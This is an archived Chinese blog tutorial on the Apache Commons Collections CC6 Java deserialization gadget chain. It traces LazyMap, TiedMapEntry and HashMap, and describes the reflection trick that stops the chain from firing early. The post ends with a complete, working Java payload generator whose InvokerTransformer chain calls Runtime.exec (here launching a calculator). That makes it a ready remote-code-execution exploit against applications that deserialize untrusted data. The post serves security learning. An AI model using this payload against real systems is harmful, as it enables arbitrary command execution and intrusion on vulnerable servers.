---
title: JAVA反序列化——CC6链
author: Infernity
blog_name: Infernity's Blog
blog_url: https://infernity.top/
source_url: https://infernity.top/2024/04/10/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC6%E9%93%BE
published_at: '2024-04-10'
archived_at: '2026-12-28'
category: 01-web-security
tags:
- JAVA
summary: CC6链其实就是URLDNS链的前半加上CC1链的后半。 链子构建入口类跟CC1链完全一致，这里不再赘述。 在找哪里调用了ChainedTransformer.transform方法时，CC1链是找到了TransformedMap类。而这里是选择了LazyMap类里的get方法。
  12345678public Obje...
license: 版权归原作者所有
content_hash: sha256:743385e108374713c30456932cdeb0093854e04d25048951a709ede76bf56acb
---

> **原文标题**：JAVA反序列化——CC6链
> **作者 / 博客**：Infernity（[Infernity's Blog](https://infernity.top/)）
> **原文链接**：<https://infernity.top/2024/04/10/JAVA%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96-CC6%E9%93%BE>
> **发布日期**：2024-04-10 ｜ **归档日期**：2026-12-28
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

CC6链其实就是URLDNS链的前半加上CC1链的后半。

![思维导图](./images/01.webp)

# 链子构建

入口类跟CC1链完全一致，这里不再赘述。

在找哪里调用了ChainedTransformer.transform方法时，CC1链是找到了TransformedMap类。而这里是选择了LazyMap类里的get方法。

![image-20240410110401378](./images/02.webp)

```java
public Object get(Object key) {
    if (map.containsKey(key) == false) {             //注意这里需要LazyMap的factory属性是空，这里我们后面再说。
        Object value = factory.transform(key);           //此处的factory如果是ChainedTransformer，就可以完成链子
        map.put(key, value);
        return value;
    }
    return map.get(key);
}
```

然后继续找哪里调用了get方法。

---

最终在TiedMapEntry类里找到了它的getValue()方法里调用了get：

```java
public Object getValue() {
    return map.get(key);                    //此处get如果是LazyMap，就可以完成链子
}
```

然后也是这个类的hashCode()方法里调用了它的getValue()方法，这样与前面也串联起来了。

```java
public int hashCode() {
    Object value = getValue();           //调用getValue()方法
    return (getKey() == null ? 0 : getKey().hashCode()) ^
           (value == null ? 0 : value.hashCode());
}
```

直至hashCode前面的部分在URLDNS链中有讲过，这里不再赘述。这里主要研究TiedMapEntry类。

---

```java
public TiedMapEntry(Map map, Object key) {
    super();
    this.map = map;
    this.key = key;
}
```

它需要的参数很简单，一个map，这里就是我们需要传入的LazyMap，还有一个key，这里用不到可以随便传。

LazyMap里同样有decorate方法，可以修饰map。

```java
public static Map decorate(Map map, Transformer factory) {
    return new LazyMap(map, factory);
}
```

我们先new一个LazyMap对象，并把ChainedTransformer传入：

```java
Map<Object,Object> lazymap = LazyMap.decorate(new HashMap<>(), chainedTransformer);
```

然后new一个TiedMapEntry对象

```java
TiedMapEntry tiedMapEntry = new TiedMapEntry(lazymap,"aaa");
```

---

接下来我们new一个HashMap对象，因为这个类是readObject入口。

```java
HashMap<Object,Object> map = new HashMap<>();
map.put(tiedMapEntry,"bbb");
```

# 问题&解决

那么正常来说，我们直接序列化反序列化就可以了。但是别忘了，我们在URLDNS链里也提到过，如果现在序列化，在put方法里会直接调用hash方法执行整条链子，触发payload，并修改了hashCode值，导致反序列化的时候不会触发payload。

那这里还是老方法，通过反射来修改put里的key，这里就是tiedMapEntry，而tiedMapEntry里放的LazyMap，所以我们只需要把LazyMap里的factory改成空就行了。

```java
Map<Object,Object> lazymap = LazyMap.decorate(new HashMap<>(), new ConstantTransformer(Runtime.class));              //在newLazyMap对象的时候，把factory属性随便写个没用的Transformer
…………
…………
//反射修改factory属性
Class c = LazyMap.class;    //获取LazyMap对象的类
Field factoryfield = c.getDeclaredField("factory");    //获取LazyMap对象的类中的factory属性
factoryfield.setAccessible(true);     //因为factory是private的变量，所以需要设置
factoryfield.set(lazymap,chainedTransformer);    //设置factory值chainedTransformer
```

```java
public static void main(String[] args) throws Exception{
    //序列化InvokerTransformer，反射调用exec函数执行命令。
    Transformer[] transformers = new Transformer[]{
            new ConstantTransformer(Runtime.class),
            new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
            new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
            new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"mate-calc"})
    };
    ChainedTransformer chainedTransformer =  new ChainedTransformer(transformers);

    //生成LazyMap对象并将其传给TiedMapEntry
    Map<Object,Object> lazymap = LazyMap.decorate(new HashMap<>(), new ConstantTransformer(Runtime.class));
    TiedMapEntry tiedMapEntry = new TiedMapEntry(lazymap,"aaa");

    HashMap<Object,Object> map = new HashMap<>();
    map.put(tiedMapEntry,"bbb");      //在put的时候lazymap里的factory属性是空，就不会触发hash

    //反射修改factory属性
    Class c = LazyMap.class;    //获取LazyMap对象的类
    Field factoryfield = c.getDeclaredField("factory");    //获取LazyMap对象的类中的factory属性
    factoryfield.setAccessible(true);     //因为factory是private的变量，所以需要设置
    factoryfield.set(lazymap,chainedTransformer);    //设置factory值chainedTransformer

    serialize(map);//在序列化的时候factory值又变成了chainedTransformer
}
```

但是改成这样还是不能反序列化执行命令。

还记得最开始LazyMap类里的get方法有一个if判断吗？

```java
public Object get(Object key) {
    if (map.containsKey(key) == false) {             //注意这里需要LazyMap的factory属性是空，这里我们后面再说。
        Object value = factory.transform(key);           //此处的factory如果是ChainedTransformer，就可以完成链子
        map.put(key, value);
        return value;
    }
    return map.get(key);
}
```

这里在序列化的时候，我们确确实实让LazyMap的factory属性是空了，但是，进入这个if后，执行了map.put(key, value);就会让LazyMap的factory属性不是空了。

所以，我们需要手动将LazyMap的factory属性置空，只需要在map.put(tiedMapEntry,”bbb”);后移除key即可：

```java
map.put(tiedMapEntry,"bbb");
lazymap.remove("aaa");
```

至此，我们的整条CC6链写完了。

![image-20240410131412406](./images/03.webp)

# 完整CC6链

```java
import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import java.io.FileOutputStream;
import java.io.IOException;
import java.io.ObjectOutputStream;
import java.lang.reflect.Field;
import java.net.URL;
import java.util.HashMap;
import java.util.Map;

public class CC6TEST {
    public static void main(String[] args) throws Exception{
        //序列化InvokerTransformer，反射调用exec函数执行命令。
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}),
                new InvokerTransformer("exec",new Class[]{String.class},new Object[]{"mate-calc"})
        };
        ChainedTransformer chainedTransformer =  new ChainedTransformer(transformers);

        //生成LazyMap对象并将其传给TiedMapEntry
        Map<Object,Object> lazymap = LazyMap.decorate(new HashMap<>(), new ConstantTransformer(Runtime.class));
        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazymap,"aaa");

        HashMap<Object,Object> map = new HashMap<>();
        map.put(tiedMapEntry,"bbb");             //在put的时候lazymap里的factory属性是空，就不会触发hash
        lazymap.remove("aaa");      //让LazyMap的factory属性置空

        //反射修改factory属性
        Class c = LazyMap.class;    //获取LazyMap对象的类
        Field factoryfield = c.getDeclaredField("factory");    //获取LazyMap对象的类中的factory属性
        factoryfield.setAccessible(true);     //因为factory是private的变量，所以需要设置
        factoryfield.set(lazymap,chainedTransformer);    //设置factory值chainedTransformer

        serialize(map);         //在序列化的时候factory值又变成了chainedTransformer
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("serialize"));
        oos.writeObject(obj);
    }
}
```
